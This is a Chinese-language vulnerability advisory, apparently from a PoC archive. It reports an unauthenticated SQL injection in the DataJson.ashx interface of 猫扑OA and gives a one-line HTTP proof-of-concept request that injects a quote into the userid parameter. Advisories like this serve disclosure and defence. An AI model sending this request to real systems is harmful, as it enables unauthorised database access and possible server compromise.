---
title: 猫扑OA DataJson.ashx 存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 猫扑OA
published: '2025-11-17'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10346.html
biupoc_url: https://poc.biu.life/ti/B-2tcRo085qdeV242QBZR1o6r3yS3MFYrUlV2A-cZiBH36P0oZYBcpVaxwXGlkIC9LRShOPikzzqi06Ql0F4ozYbITBE26U
references:
- https://www.ddpoc.com/DVB-2025-10346.html
- https://www.gm7.org/archives/32778
- https://www.gm7.org/archives/16936
- https://www.gm7.org/archives/3327
- https://cn-sec.com/archives/4717710.html
- https://www.ddpoc.com/DVB-2023-5668.html
- https://www.ddpoc.com/DVB-2022-3897.html
---

# 猫扑OA DataJson.ashx 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/B-2tcRo085qdeV242QBZR1o6r3yS3MFYrUlV2A-cZiBH36P0oZYBcpVaxwXGlkIC9LRShOPikzzqi06Ql0F4ozYbITBE26U) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：猫扑OA
- **收录日期**：2025-11-17
- **PoC 状态**：Public

## 描述

猫扑OA DataJson.ashx接口未对用户传入的参数进行合理的校验和过滤，导致传入的参数直接携带到数据库执行，导致SQL注入漏洞，未经身份验证的攻击者可通过此漏洞获取数据库权限，深入利用可获取服务器权限。

## PoC

```http
GET /api/Html/Document/DataJson.ashx?userid=1' HTTP/1.1
```

独立文件：[`pocs/2025/2025_猫扑oa-datajson-ashx-存在sql注入漏洞.http`](../../pocs/2025/2025_猫扑oa-datajson-ashx-存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-10346.html
- https://www.gm7.org/archives/32778
- https://www.gm7.org/archives/16936
- https://www.gm7.org/archives/3327
- https://cn-sec.com/archives/4717710.html
- https://www.ddpoc.com/DVB-2023-5668.html
- https://www.ddpoc.com/DVB-2022-3897.html
